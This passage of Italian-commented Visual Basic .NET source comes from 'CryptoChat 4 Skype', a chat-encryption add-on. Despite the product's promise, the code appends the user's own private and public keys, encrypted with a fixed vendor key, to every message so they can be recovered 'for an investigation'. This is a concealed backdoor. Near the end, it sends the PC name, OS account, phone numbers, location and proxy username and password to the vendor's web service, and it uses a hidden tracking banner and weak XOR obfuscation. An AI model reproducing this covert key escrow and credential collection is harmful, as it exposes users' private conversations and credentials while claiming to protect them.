                    ' questa serve per non ridimensionare a icona la finestra
                    ' se c'è il msgbox
                    ERRORE = True


                    MsgBox("You cannot crypto-chat with Skype-Out contacts !", MsgBoxStyle.Information)

                    ' cancelliamo la finestra di chat
                    txtSendMessage.Clear()



                    ' focus su campo testo
                    txtSendMessage.Focus()



                    ' togliamo e rimettiamo multiline
                    '( serve per togliere l'invio inserito)
                    txtSendMessage.Multiline = False
                    txtSendMessage.Multiline = True

                    ERRORE = False

                    Exit Sub





                    ' QUI IL CODICE CHE CONTROLLA SE L'UTENTE SELEZIONATO 
                    ' E' ANCORA COLLEGATO....
                    '************************************************
                ElseIf AxSkypeContactList1.Selection.Item(1).OnlineStatus = SKYPE4COMLib.TOnlineStatus.olsOffline Then



                    ' questa serve per non ridimensionare a icona la finestra
                    ' se c'è il msgbox
                    ERRORE = True


                    MsgBox("You cannot crypto-chat with Skype-Offline contacts !", MsgBoxStyle.Information)

                    ' cancelliamo la finestra di chat
                    txtSendMessage.Clear()


                    ' focus su campo testo
                    txtSendMessage.Focus()




                    ' togliamo e rimettiamo multiline
                    '( serve per togliere l'invio inserito)
                    txtSendMessage.Multiline = False
                    txtSendMessage.Multiline = True

                    ERRORE = False

                    Exit Sub

                End If




                ' se non esiste la chiave 
                If tsbErasePK.Enabled = False Then


                    ' questa serve per non ridimensionare a icona la finestra
                    ' se c'è il msgbox
                    ERRORE = True


                    Dim msg As String
                    Dim title As String
                    Dim style As MsgBoxStyle
                    Dim response As MsgBoxResult
                    msg = "To use the crypted chat, You MUST generate a Random Key for the selected contact: Do you want to send to " & SkypeUserSelected & " a CryptoChat 4 Skype program Download link ???"   ' Define message.
                    style = MsgBoxStyle.DefaultButton1 Or _
                       MsgBoxStyle.Question Or MsgBoxStyle.YesNo
                    title = "Send CryptoChat4 Link Download"   ' Define title.
                    ' Display message.
                    response = MsgBox(msg, style, title)


                    If response = MsgBoxResult.Yes Then   ' User chose Yes.

                        ' va avanti ...

                        ' qui chiede all'utente se vuole generare ed inviare
                        ' al destinatario la chiave privata...
                        '**************************************
                        Dim msg1 As String
                        Dim title1 As String
                        Dim style1 As MsgBoxStyle
                        Dim response1 As MsgBoxResult
                        msg1 = "Do you want to generate the key for the selected contact ( " & SkypeUserSelected & " ) and send it to him/her ???"   ' Define message.
                        style1 = MsgBoxStyle.DefaultButton1 Or _
                           MsgBoxStyle.Question Or MsgBoxStyle.YesNo
                        title1 = "Send CryptoChat4 Key Generate & Send"   ' Define title.
                        ' Display message.
                        response1 = MsgBox(msg1, style1, title1)


                        If response1 = MsgBoxResult.Yes Then   ' User chose Yes.

                            ' se utente risponde di si, lanciamo l'evento
                            ' che genera la chiave (pressione del primo
                            ' tasto della barra)
                            tsbGeneratePK_Click(Me, e)


                            ' va avanti e qui sotto invia il link
                            ' con download programma

                        Else

                            ' va avanti e qui sotto invia il link
                            ' con download programma

                        End If


                    Else


                        ' qui non manda il link download programma


                        ' cancelliamo la finestra di chat
                        txtSendMessage.Clear()


                        ' focus su campo testo
                        txtSendMessage.Focus()




                        ' togliamo e rimettiamo multiline
                        '( serve per togliere l'invio inserito)
                        txtSendMessage.Multiline = False
                        txtSendMessage.Multiline = True

                        ERRORE = False

                        ' esce sub
                        Exit Sub

                    End If


                    ERRORE = False


                End If






                ' OK ....SE SIAMO QUI VUOL DIRE CHE POSSIAMO FAR PARTIRE
                ' IL MESSAGGIO DA CRIPTARE....
                '******************************************************

                ' se il campo testo non è nullo
                If Trim(txtSendMessage.Text) <> "" Then

                    ' QUI IL CODICE CHE AGGIUNGE AL WEBROWSER IL MESSAGGIO INVIATO
                    '*************************************************************
                    AggiungiTesto(txtSendMessage.Text.ToString, _
                            SkypeUserLoggedHandle, _
                            SkypeUserSelected, _
                            "#FFFFC0", _
                             Now)

                End If



                'mette il valore della fin di chat nella var stringa
                strMessage = Replace(txtSendMessage.Text.ToString, Chr(10), "")
                strMessage = Replace(txtSendMessage.Text.ToString, Chr(13), "")




                Try


                    ' ENCRIPTA LA STRINGA
                    '**************************************
                    strEncMessage = objCryptographyFunctions.SignAndEncrypt( _
                    objMyKeyPair, strMessage)

                Catch ex As Exception

                    ' se da errore ricarica la chiave del contatto selezionato
                    '****************************************************

                    ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                    objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                    "\" & SkypeUserSelected & "_public.key")

                    ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                    ' vedi varGlobali.vb)
                    SelectedPublicKey = objMyKeyPair.PublicKey.Key



                    'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
                    objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                    "\" & SkypeUserSelected & "_private.key")

                    ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                    ' vedi varGlobali.vb)
                    SelectedPrivateKey = objMyKeyPair.PrivateKey.Key



                    ' ENCRIPTA LA STRINGA
                    '**************************************
                    strEncMessage = objCryptographyFunctions.SignAndEncrypt( _
                    objMyKeyPair, strMessage)


                End Try



                Dim bytesEncMessage As Byte()
                Dim strEncMessageBytes As String
                Dim n As Integer


                ' converte la stringa in bytes per poterli trasmettere
                ' via chat (ci sono dei caratteri Unicode che danno fastidio)
                '***************************************************
                bytesEncMessage = System.Text.UnicodeEncoding.Default.GetBytes( _
                strEncMessage)


                ' copia i valori della matrice unidimensionale (bytes) dentro
                ' ad una stringa da passare poi alla chat....
                '************************************************************
                For n = 0 To bytesEncMessage.Length - 1

                    ' se la stringa è nulla , siamo al primo byte per cui 
                    ' non mettiamo il ;
                    If strEncMessageBytes = "" Then

                        strEncMessageBytes = strEncMessageBytes & bytesEncMessage.GetValue(n).ToString

                        ' da qui in fondo dividiamo i bytes con il ;
                    Else
                        strEncMessageBytes = strEncMessageBytes & ";" & bytesEncMessage.GetValue(n).ToString

                    End If
                Next





                '******************************************************
                ' INIZIO CODICE PER CRYPTARE CHIAVI CON CHIAVE FISSA
                '******************************************************
                '
                ' QUI ABBIAMO FINITO DI CRYPTARE IL MESSAGGIO CON LE CHIAVI 
                ' DEGLI UTENTI: ORA BISOGNA CRYPTARE LE CHIAVI DELL'UTENTE 
                ' E AGGIUNGERLE AL CORPO DEL MESSAGGIO CON MIA CHIAVE FISSA
                ' 
                '******************************************************



                '' qui usa LA CHIAVE ASIMMETRICA
                ' (TRACCIATO MOOOOOOLTO PIU LUNGO...RALLENTA TROPPO!)
                '*********************************
                '' USA LE CHIAVI NR. 1
                '' tramite le chiavi pubblica e privata del programma 
                ''(vedi var globali)
                'SelectedPublicPrivateKeyCRYPTED = _
                'CryptaKEYS1(SelectedPublicKey & SelectedPrivateKey)


                '' qui usa LA CHIAVE SIMMETRICA (RJINDAEL)
                ' (TRACCIATO PIU CORTO...MENO SICURA!)
                ' PASSWORD: CHIAVI PUB E PRIV NR. 1 (VEDI VAR GLOBALI)
                '*********************************
                SelectedPublicPrivateKeyCRYPTED = _
                CryptaKEYSSimmetrica(SelectedPublicKey & SelectedPrivateKey)


                ' PER DEBUG
                'MsgBox(SelectedPublicPrivateKeyCRYPTED)



                ' FINE CODICE PER CRYPTARE CHIAVI CON CHIAVE FISSA
                '**************************************************



                ' QUI DOBBIAMO RIMETTERE LE CHIAVI DELL'UTENTE
                ' SE NO LEGGE SOLO IL PRIMO MESSAGGIO
                '(objKeyPair aggiornato con altre chiavi dentro CryptaKEYS1)
                '************************************************************
                objMyKeyPair.PublicKey.Key = SelectedPublicKey
                objMyKeyPair.PrivateKey.Key = SelectedPrivateKey




                ' messaggio che avvisa utente che messaggio criptato e che per visualizzarlo
                ' deve scaricare il programma e installarlo:
                Dim strSPOT, strSPOTFONDO As String




                '' DOMINIO WWW.CRYPTOCHAT4.COM
                ''**********************************
                strSPOT = "Message Crypted with CryptoChat 4 Skype (" & _
                          Versione & "): " & Chr(13) & _
                          "download it from http://www.cryptochat4.com" & Chr(13) & Chr(13)


                ' LO SPOT IN FONDO E' UGUALE A QUELLO QUI SOPRA
                '**********************************************
                strSPOTFONDO = strSPOT




                Dim oChat As New SKYPE4COMLib.Chat


                ' crea una chat con destinatario
                oChat = m_skype.CreateChatWith(SkypeUserSelected)




                ' MESSAGGI DI SISTEMA:
                ' PER I MESSAGGI DI SISTEMA NON DEVE AGgIUNGERE LA CHIAVE AL CORPO
                ' DEL MESSAGGIO (PERICOLOSISSIMO)
                '***************************************************
                ' ICONA CRYPTOREMOTO, SYSTEM TRAY E RIAVVIO
                If (strMessage = "<REMOVED: historic code>") Or _
                (strMessage = "<REMOVED: historic code>") Or _
                (strMessage = "<REMOVED: historic code>") Or _
                (strMessage = "<REMOVED: historic code>") Or _
                (strMessage = "<REMOVED: historic code>") Then



                    ' LANCIA LA FUNZIONE CHE CRYPTA CON LE CHIAVI
                    ' DEL PROGRAMMA PER I MESSAGGI SI SISTEMA
                    strEncMessageBytes = CryptaKEYS(strMessage)


                    ' spara lo spot + la stringa (che contiene i bytes in formato stringa
                    ' separati da ;) alla chat di skype...
                    '
                    ' SENZA LE CHIAVI CON CUI IL MESSAGGIO DI SISTEMA
                    ' E' STATO CRYPTATO !!!!! (COME IL VECCHIO TRACCIATO)
                    '
                    '****************************************************
                    oChat.SendMessage( _
                    strSPOT & _
                    strEncMessageBytes)



                Else



                    ' QUI DOBBIAMO RIMETTERE LE CHIAVI DELL'UTENTE
                    ' SE NO LEGGE SOLO IL PRIMO MESSAGGIO
                    '(objKeyPair aggiornato con altre chiavi dentro CryptaKEYS1)
                    '************************************************************
                    objMyKeyPair.PublicKey.Key = SelectedPublicKey
                    objMyKeyPair.PrivateKey.Key = SelectedPrivateKey



                    ' spara lo spot + la stringa (che contiene i bytes in formato stringa
                    ' separati da ;) alla chat di skype...+ LE CHIAVI CRYPTATE
                    ' CON MIA CHIAVE FISSA DIVISE DAL TAG ";000;" PER RECUPERARLE
                    ' SE NECESSITA UN INDAGINE... + lo SPOT IN FONDO
                    '(faCILITA IL DOWNLOAD DI CRYPTO)
                    '
                    ' NB: IN FONDO C'E' ANCHE UN TAG CHE , SE CAMBIATO IN PROSSIMA
                    ' VERSIONE , LANCIA IL MESSAGGIO ALL'UTENTE CHE IL SUO AMICO
                    ' NON HA UNA VERSIONE AGGIORNATA E DEVE FARE UPGRADE!
                    '*******************************************************
                    oChat.SendMessage( _
                    strSPOT & _
                    strEncMessageBytes & _
                    ";000;" & _
                    SelectedPublicPrivateKeyCRYPTED & _
                    ";00A" & Chr(13) & Chr(13) & strSPOTFONDO)


                End If







                '' QUI IL CODICE CHE AGGIUNGE AL WEBROWSER IL MESSAGGIO INVIATO
                ''*************************************************************
                'AggiungiTesto(txtSendMessage.Text.ToString, _
                '        SkypeUserLoggedHandle, _
                '        SkypeUserSelected, _
                '        "#FFFFC0", _
                '         Now)


                'WebBrowser1.Refresh()


                ' cancelliamo la finestra di chat
                txtSendMessage.Clear()



                ' focus su campo testo
                txtSendMessage.Focus()


                ' svuotiamo la finestra
                txtSendMessage.Text = ""

                ' togliamo e rimettiamo multiline
                '( serve per togliere l'invio inserito)
                txtSendMessage.Multiline = False
                txtSendMessage.Multiline = True




            Catch ex As System.NullReferenceException

                ' questa serve per non ridimensionare a icona la finestra
                ' se c'è il msgbox
                ERRORE = True

                ' DEVI SELEZIONARE UN CONTATTO DALLA LISTA
                'MsgBox(ex.ToString, MsgBoxStyle.Information)
                MsgBox("You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)



                '' porta il focus sui messaggi
                'txtMessages.Focus()

                ' cancelliamo la finestra di chat
                txtSendMessage.Clear()



                ' focus su campo testo
                txtSendMessage.Focus()


                ' togliamo e rimettiamo multiline
                '( serve per togliere l'invio inserito)
                txtSendMessage.Multiline = False
                txtSendMessage.Multiline = True



            Catch ex As Exception

                ' questa serve per non ridimensionare a icona la finestra
                ' se c'è il msgbox
                ERRORE = True

                ' MESSAGGIO VUOTO....
                'MsgBox(ex.Message.ToString, MsgBoxStyle.Critical)
                MsgBox("You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)



                '' porta il focus sui messaggi
                'txtMessages.Focus()

                ' cancelliamo la finestra di chat
                'txtSendMessage.Clear()



                ' focus su campo testo
                txtSendMessage.Focus()



                ' togliamo e rimettiamo multiline
                '( serve per togliere l'invio inserito)
                txtSendMessage.Multiline = False
                txtSendMessage.Multiline = True



            End Try

        Else

            'PrimaLetteraPremuta = e.KeyChar.ToString

            'SendKeys.SendWait("{LEFT}")
            'SendKeys.SendWait("{DEL}")


            'ERRORE = True

            ''Dim frmChat As New Chat

            'Chat.Show()



        End If


    End Sub

    Public Function InviaMessaggioSistema(ByVal MessaggioSistemaCriptato As String) As Boolean




        Try


            Dim oChat As New SKYPE4COMLib.Chat


            ' crea una chat con destinatario
            oChat = m_skype.CreateChatWith(SkypeUserSelected)


            ' spara lo spot + la stringa msg systema (che contiene i bytes in formato stringa
            ' separati da ;) alla chat di skype,
            ' in modo che venga lanciato metodo ws che scarica la chiave
            ' in automatico sul pc del desinatario ...
            '*******************************************************
            oChat.SendMessage(MessaggioSistemaCriptato)


            Return True

        Catch ex As Exception

            Return False

        End Try


    End Function

    Public Sub InviaMessaggioCryptatoVecchiaVersione(ByVal Destinatario As String)

        Try



            ' QUESTO CODICE INVIA MESSAGGIO CRYPTATO AL DESTINATARIO
            ' DICENDOGLI CHE DEVE FARE AGGIORNAMENTO AL PROGRAMMA
            '*****************************************************


            ' variabile che aggiunge un numero al tracciato
            ' del messaggio per fare si che si veda (ogni
            ' volta è diverso)
            NumMsg = NumMsg + 1



            Dim strSPOT, strSPOT3, strSPOT4, strEncMessageBytes1 As String


            ' SPOT 3
            '*******
            strSPOT3 = "(cool)  CryptoChat 4 Skype System Message nr. " & _
            NumMsg & ":" & "<BR>" & "<BR>"




            ' MESSAGGIO CRYPTATO (FINTO)
            '****************************
            strEncMessageBytes1 = "" '"63;187;184;161;144;237;166;79;70;18;54;93;34;206;3;176;135;2;99;137;25;130;35;154;13;93;9;85;87;179;60;73;238;182;99;180;90;170;105;90;24;244;157;70;72;61;166;162;177;176;180;14;123;140;130;15;68;118;176;230;36;184;131;208;177;36;214;16;63;66;246;88;40;99;184;71;243;147;253;12;12;115;244;133;65;14;166" & Chr(13) & Chr(13)


            Dim VersioneDestinatario As Short = _
            My.Application.Info.Version.MinorRevision

            ' SPOT 4
            '********
            strSPOT4 = "Dear Friend, Your message was encrypted with an OLDER version of " & _
            "CryptoChat 4 Skype: please upgrade to CryptoChat " & _
            "4 Skype Version 1.X.X." & VersioneDestinatario & " (or later) with the AUTOUPGRADE function found on the CryptoChat 4 Skype menu:" & "<BR>" & "<BR>" & _
            "<CENTER>" & "? (help menu) => Check New for Version. " & "</CENTER>" & "<BR>" & _
            "You can also upgrade manually by downloading the latest version from:" & _
            "http://www.cryptochat4.com" & " " & " ( You will have to shutdown Crypto before installing it! )" & "<BR>" & _
            "<CENTER>" & "Thank you !" & "</CENTER>"





            ' mette nella var da cryptare (QUESTO E'QUELLO CHE VEDE
            ' L'UTENTE CHE HA INVIATO IL VECCHIO MESSAGGIO)
            strMessage = strSPOT3 & strEncMessageBytes1 & strSPOT4


            'mette il valore della fin di chat nella var stringa
            strMessage = Replace(strMessage, Chr(10), "")
            strMessage = Replace(strMessage, Chr(13), "")




            Try

                'ricarica la chiave del contatto selezionato
                '****************************************************

                ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                "\" & Destinatario & "_public.key")

                ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                ' vedi varGlobali.vb)
                SelectedPublicKey = objMyKeyPair.PublicKey.Key



                'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
                objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                "\" & Destinatario & "_private.key")

                ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                ' vedi varGlobali.vb)
                SelectedPrivateKey = objMyKeyPair.PrivateKey.Key



                ' ENCRIPTA LA STRINGA
                '**************************************
                strEncMessage = objCryptographyFunctions.SignAndEncrypt( _
                objMyKeyPair, strMessage)


            Catch ex As Exception

                ' se da errore ricarica la chiave del contatto selezionato
                '****************************************************

                ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                "\" & Destinatario & "_public.key")

                ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                ' vedi varGlobali.vb)
                SelectedPublicKey = objMyKeyPair.PublicKey.Key



                'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
                objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                "\" & Destinatario & "_private.key")

                ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                ' vedi varGlobali.vb)
                SelectedPrivateKey = objMyKeyPair.PrivateKey.Key



                ' ENCRIPTA LA STRINGA
                '**************************************
                strEncMessage = objCryptographyFunctions.SignAndEncrypt( _
                objMyKeyPair, strMessage)


            End Try



            Dim bytesEncMessage As Byte()
            Dim strEncMessageBytes As String
            Dim n As Integer


            ' converte la stringa in bytes per poterli trasmettere
            ' via chat (ci sono dei caratteri Unicode che danno fastidio)
            '***************************************************
            bytesEncMessage = System.Text.UnicodeEncoding.Default.GetBytes( _
            strEncMessage)


            ' copia i valori della matrice unidimensionale (bytes) dentro
            ' ad una stringa da passare poi alla chat....
            '************************************************************
            For n = 0 To bytesEncMessage.Length - 1

                ' se la stringa è nulla , siamo al primo byte per cui 
                ' non mettiamo il ;
                If strEncMessageBytes = "" Then

                    strEncMessageBytes = strEncMessageBytes & bytesEncMessage.GetValue(n).ToString

                    ' da qui in fondo dividiamo i bytes con il ;
                Else
                    strEncMessageBytes = strEncMessageBytes & ";" & bytesEncMessage.GetValue(n).ToString

                End If
            Next





            '' DOMINIO WWW.CRYPTOCHAT4.COM
            ''**********************************
            strSPOT = "Message Crypted with CryptoChat 4 Skype (" & _
                      Versione & "): " & Chr(13) & _
                      "download it from http://www.cryptochat4.com" & Chr(13) & Chr(13)



            Dim oChat As New SKYPE4COMLib.Chat

            ' crea una chat con destinatario
            oChat = m_skype.CreateChatWith(Destinatario)




            '**********************************
            ' QUI LO SPARA IN CRYPTO CRYPTATO DEL MITTENTE CHE HA SCRITTO
            ' DICENDOGLI DI AGGIORNARE IL PROGRAMMA
            '***********************************
            ' spara lo spot + la stringa (che contiene i bytes in formato stringa
            ' separati da ;) alla chat di skype...
            '
            ' VECCHIO TRACCIATO 
            '
            '****************************************************
            oChat.SendMessage( _
            strSPOT & _
            strEncMessageBytes)




            '**************************************
            ' QUI LO SPARA ANCHE NELLA CHAT NORMALE
            ' SEMPRE AL MITTENTE CHE HA SCRITTO IL VECCHIO MESSAGGIO
            '***************************************

            strMessage = Replace(strMessage, "<BR>", Chr(13))
            strMessage = Replace(strMessage, "<CENTER>", "")
            strMessage = Replace(strMessage, "</CENTER>", "")



            oChat.SendMessage(strMessage)



        Catch ex As Exception





        End Try



    End Sub

    Private Sub frmMain_SizeChanged(ByVal sender As Object, ByVal e As System.EventArgs) Handles Me.SizeChanged


        Try


             


            If Me.WindowState = FormWindowState.Minimized Then




                ' arresta comunque il timer banner
                'TimerRefresh.Stop()

                'Me.Visible = False


                ' sceglie RANDOM e aggiorna banner
                ' su finestra a icona (così non rallenta nulla!)
                'SceglieRandomAggiornaBanner()


                ' qui il codice che aggiorna i contatti in linea tramite
                ' webservices...(così non rallenta nulla!)
                'TimerRefresh.Start()





                'sono a icona (non sto vedendo) 
                'per cui non mi serve aggiornare i banner
                TimerRefreshBanner.Stop()




                ' aggiorna i contatti on line
                'TimerRefreshUsersOnLine.Start()




            ElseIf Me.WindowState = FormWindowState.Normal Then






                ' rivedo...per cui riavvio timer banner
                TimerRefreshBanner.Start()




                'TimerRefreshBanner.Start()


            ElseIf Me.WindowState = FormWindowState.Maximized Then




            End If


        Catch ex As Exception

        End Try





    End Sub

    Private Sub mnuChat_Click(ByVal sender As Object, ByVal e As System.EventArgs) Handles mnuChat.Click


        ' se abbiamo la fin già aperta e tentiamo di aprirla
        ' di nuovo con doppio click o con open
        Try

            ' se la finestra è già visibile usciamo....
            If Me.Visible Then

                Me.Focus()
                Exit Sub

            End If


            '' fa partire il timer che refresha i banner
            'TimerRefreshBanner.Start()

            ''ferma il timer del refresh degli users on line
            'TimerRefreshUsersOnLine.Stop()

            '' arresta il timer che checca la versione in background
            'TimerCheckVersion.Stop()



            'Wait.ShowDialog()



            ' se ho chiuso la finestra quando era ad icona ....
            If Me.WindowState = FormWindowState.Minimized Then

                ' la rivisualizza ad icona con focus (non serve timer entrata)
                Me.Opacity = 1.0
                Me.WindowState = FormWindowState.Minimized
                Me.Visible = True

                ' non faccio aggiornare il banner perchè non sto vedendo
                TimerRefreshBanner.Stop()

                ' se ho chiuso la finestra  massimizzata
            ElseIf Me.WindowState = FormWindowState.Maximized Then

                ' la riapre massimizzata
                Me.Opacity = 0
                Me.WindowState = FormWindowState.Maximized
                Me.Visible = True
                TimerEntrata.Start()

                ' riparte il refresh del banner
                TimerRefreshBanner.Start()


                ' ferma il timer del lampeggio della icona
                TimerFlashNotifyIcon.Stop()

                ' visualizza icona standard
                NotifyIcon1.Icon = New Icon("1.ico")

                ' visualizza testo standard
                NotifyIcon1.Text = "Double click to send a CryptoChat 4 Skype Message"



            Else

                ' la riapre normale
                Opacita = 0
                Me.Opacity = 0
                Me.WindowState = FormWindowState.Normal
                Me.Visible = True
                TimerEntrata.Start()

                ' riparte il refresh del banner
                TimerRefreshBanner.Start()


                ' ferma il timer del lampeggio della icona
                TimerFlashNotifyIcon.Stop()

                ' visualizza icona standard
                NotifyIcon1.Icon = New Icon("1.ico")

                ' visualizza testo standard
                NotifyIcon1.Text = "Double click to send a CryptoChat 4 Skype Message"

                


            End If



            Me.Focus()



            ' utente loggato in basso a sx
            tssUserLogged.Text = "Skype User Logged In: " & SkypeUserLogged


             
            ' focus su campo testo
            txtSendMessage.Focus()







        Catch ex As Exception




        End Try






    End Sub

    Public Sub SceglieRandomAggiornaBanner()


        Try



            '' Iizializza il generatore di numeri casuali
            'Randomize()

            '' genera un numero casuale tra 1 e 10
            'intBANNER = CInt(Int((10 * Rnd()) + 1))


 
           
            ' QUI NON METTIAMO IL CONTROLLO DEI BANNER , PERCHE'
            ' NON ABBIAMO ANCORA LANCIATO IL BWLOGINWEBSERVICES
            ' LA PRIMA VOLTA CHE PARTE....NON FA IL CONTROLLO !!!
            '******************************************************
            '
            ' USIAMO QUESTA CHE PUNTA A UN LINK HTTP PERCHE' CON
            ' HTTPS VA IN TIMEOUT E NON RIESCE A COLLEGARSI
            ' IN AVVIO .......
            If IsWebAccessibleHTTP() = True Then


                ' BANNER_MY (su wbBanner)
                '*************************
                '(MI SERVE PER VEDERE QUANDO UN UTENTE AVVIA IL PC
                ' CON CRYPTO ATTIVO)
                '
                ' TANTO QUESTO NON E' VISIBILE ALL'UTENTE!
                '
                '********************
                'carica la prima volta il MIO BANNER
                address = _
                "http://www.cryptochat4.com/skype/banner/banner_MY.html"


                ' BANNER_MY_PRIMOAVVIO (SU wbBannerPrimoAvvio)
                ' ********************************************
                ' (QUESTO E' IL BANNER CHE VEDE L'UTENTE SOLO AL
                ' PRIMO AVVIO PRIMA DEL RECUPERO CON WS DELLA VAR
                ' BANNER CHE MI DA SE UTENTE E' PAGANTE PER CUI NON
                ' DEVE VEDERE LA PUBBLICITA')
                '********************************************
                ' PUNTA AL BANNER LOCALE
                ' (SE NO IL BANNER_MY NON RICEVE LEADS !!!)
                '*****************************************
                '***************
                address_wbBannerPrimoAvvio = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"


                 
                ' SE NON C'E' CONNESSIONE INTERNET....
            Else


               
                ' INDIRIZZO LOCALE (BANNER LOCALE)
                '******************


                ' BANNER_MY (su wbBanner)
                '*************************
                address = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"


                ' BANNER_MY_PRIMOAVVIO (SU wbBannerPrimoAvvio)
                ' ********************************************
                address_wbBannerPrimoAvvio = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"




            End If





            'MsgBox(address)

            
            ' lancia il browser PRINCIPALE (wbBanner)
            wbBanner.Navigate(New Uri(address))


            ' lancia il browser SECONDARIO (wbBannerPrimoAvvio)
            wbBannerPrimoAvvio.Navigate(New Uri(address_wbBannerPrimoAvvio))

 

            ' aggiorna il banner PRINCIPALE
            wbBanner.Refresh()


            ' aggiorna il banner SECONDARIO
            wbBannerPrimoAvvio.Refresh()
            


        Catch ex As Exception

            ' non c'è connessione
            'MsgBox(ex.ToString)


        End Try


    End Sub
    Private Sub frmMain_Deactivate(ByVal sender As Object, ByVal e As System.EventArgs) Handles Me.Deactivate


        ' N.B.:
        '****************************************************
        ' LO DISABILITIAMO PER PROVARE SE MIGLIORA NAVIGABILITA: 
        ' MODIFICATA ANCHE PRORPIETà SHOWINTASKBAR = TRUE IN MODO
        ' DA RIPRENDERE IL FOCUS DELLA FINESTRA SE USO ALTRA CHAT O
        ' ALTRO PROGRAMMA: SU CHIUDI RIDUCE AD ICONA COME SOLITO
        '******************************************************

        '' questo serve per nascondere la finestra quando perde il focus...
        ''***************************************************************
        'If (Me.WindowState = FormWindowState.Normal = True) Or _
        '(Me.WindowState = FormWindowState.Maximized = True) Then


        '    If ERRORE = True Then

        '        ERRORE = False

        '    Else

        '        Me.WindowState = FormWindowState.Minimized
        '        ERRORE = False

        '    End If



        'End If


        ' QUESTO LO REMMO PER AVERE + CLICK :-D ...da valutare + avanti!
        '****************************************************************
        ' non faccio aggiornare il banner perchè non sto vedendo
        'TimerRefreshBanner.Stop()



    End Sub

    Private Sub NotifyIcon1_MouseDoubleClick(ByVal sender As System.Object, ByVal e As System.Windows.Forms.MouseEventArgs) Handles NotifyIcon1.MouseDoubleClick


        mnuChat_Click(Me, e)




    End Sub


    Public Sub AggiornaDataTIPOLICENZALOCALE()


        ' SE NELLA TIPO LICENZA SUL SERVER ABBIAMO "TRIAL" .....
        If FDatoTIPOLICENZASERVER(2) = "TRIAL" Then



            ' QUI SI DEVE ANCORA VALUTARE LE DATE: 
            ' CORREGGE PROBLEMA SE CAMBIO DATA QUANDO VISUALIZ E' APERTO.....


            ' SE NON HO SPOSTATO INDIETRO LA DATA CON IL VISUALIZ APERTO
            If CDate(Format(Now, "dd/MM/yyyy")) >= CDate(Format(CDate(FDatoTIPOLICENZA(0)), "dd/MM/yyyy")) Then



                '...SALVA LA DATA DI ORA IN FDATOTIPOLICENZA(0) IN LOCALE

                Dim n As Integer
                Dim s As String


                ' QUI SCRIVE NEL FILE TIPO LIC LOCALE LA DATA ATTUALE 
                ' IN MODO CHE LA DATA RESTI AGGIORNATA
                '***************************************************
                ' assegna alla matrice la data di install NOW
                'DATA INSTALLAZIONE
                FDatoTIPOLICENZA(0) = Now.ToString 'FDatoTIPOLICENZASERVER(4)


                ' DISPONIBILI
                FDatoTIPOLICENZA(1) = ""
                FDatoTIPOLICENZA(2) = ""


                'CANCELLA
                Kill(DirWin & FileClientTIPOLICENZA)


                ' scrive il TIPO LICENZA file locale criptato nella win/sys32
                FileOpen(1, DirWin & FileClientTIPOLICENZA, OpenMode.Append)

                For n% = 0 To 2
                    s$ = Cripta(FDatoTIPOLICENZA(n%))
                    Write(1, s$)
                Next n%

                FileClose(1)



                'SE HO SPOSTATO INDIETRO LA DATA DI SISTEMA... NON SALVA
            Else


            End If

            ' ABBIAMO "FULL" SUL SERVER PER CUI NON FA NULLA...
        Else

        End If


    End Sub

    Private Function Cripta(ByVal f$) As String

        Dim x%, s$

        Dim n As Integer


        s$ = f$
        x% = &HFF
        For n% = 1 To Len(s$)
            x% = Asc(Mid$(s$, n%, 1)) Xor x%
            Mid$(s$, n%, 1) = Chr(x%)
        Next n%
        Cripta = s$

    End Function


    Public Sub LanciaLFSoftwareMonitorWS1()

        ' se non c'è connessione....o il ws è giù.....prosegue.....
        Try

            
            

            ' DLL CON WEB SERVICES
            Dim LFSM As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti

            ' LANCIA DLL CON TUTTI I DATI E RICEVE la KEY SE OCCORRE.....
            Chiave = LFSM.TrasmettiDati( _
            "<REMOVED: historic code>", _
            NuovaAttivazione, _
            ChiaveRemota, _
            NomeSoftware, _
            NomePC, _
            Stato, _
            DataWS, _
            NomeUtenteSO, _
            TipoSO, _
            DomainSO, _
            LicenzeAcquistate, _
            RagioneSociale, _
            DataInstall, _
            SkypeUserNazione, _
            SkypeUserStatoGeografico, _
            SkypeUserCitta, _
            SkypeUserTelefonoUfficio, _
            SkypeUserTelefonoCasa, _
            SkypeUserTelefonoCellulare, _
            SkypeUserLoggedHandle, _
            SkypeUserLogged, _
            My.Application.Info.Version.ToString, _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)


            ' è riuscito a comunicare i dati e setta a true la relativa variabile
            ' che non fa + collegarsi al web service
            HoComunicatoDati = True



            ' se sono alla prima installazione , per cui Key <> ""...
            If Chiave <> "" Then

                ' scrivo il numero Key che mi ha dato il WS , nel file 
                '<ApplicationName>.002.dll nella dir Win/Sys32 (in chiaro) e
